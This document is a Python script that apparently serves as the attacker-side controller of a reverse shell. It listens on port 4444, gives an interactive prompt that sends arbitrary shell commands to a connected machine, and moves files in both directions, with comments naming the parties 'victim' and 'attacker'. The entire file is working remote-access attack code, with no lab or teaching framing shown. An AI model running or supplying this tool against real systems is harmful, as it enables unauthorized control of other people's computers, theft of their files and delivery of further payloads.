import socket

def receive_data(client):
    data = b""
    while b"<END>" not in data:
        part = client.recv(4096)
        if not part:
            break
        data += part
    return data.replace(b"<END>", b"")

server = socket.socket()
server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
server.bind(("0.0.0.0", 4444))
server.listen(1)

print("Waiting for connection...")

client, addr = server.accept()
print(f"Connected from {addr}")

while True:
    command = input("Shell> ")

    if command.lower() == "exit":
        client.send(b"exit")
        break

    # DOWNLOAD (victim → attacker)
    if command.startswith("download "):
        client.send(command.encode())

        try:
            data = receive_data(client)

            if data.startswith(b"ERROR"):
                print(data.decode())
                continue

            filename = command.split(" ", 1)[1]

            with open(filename, "wb") as f:
                f.write(data)

            print(f"[+] Downloaded {filename}")

        except Exception as e:
            print("Download failed:", e)

        continue

    # UPLOAD (attacker → victim)
    if command.startswith("upload "):
        filename = command.split(" ", 1)[1]

        try:
            with open(filename, "rb") as f:
                data = f.read()
            client.send(command.encode())
            client.send(data + b"<END>")
        except:
            print("File not found")
            continue

        response = receive_data(client)
        print(response.decode())
        continue

    # NORMAL COMMAND
    client.send(command.encode())

    try:
        output = receive_data(client)
        print(output.decode())
    except:
        print("Connection lost")
        break

client.close()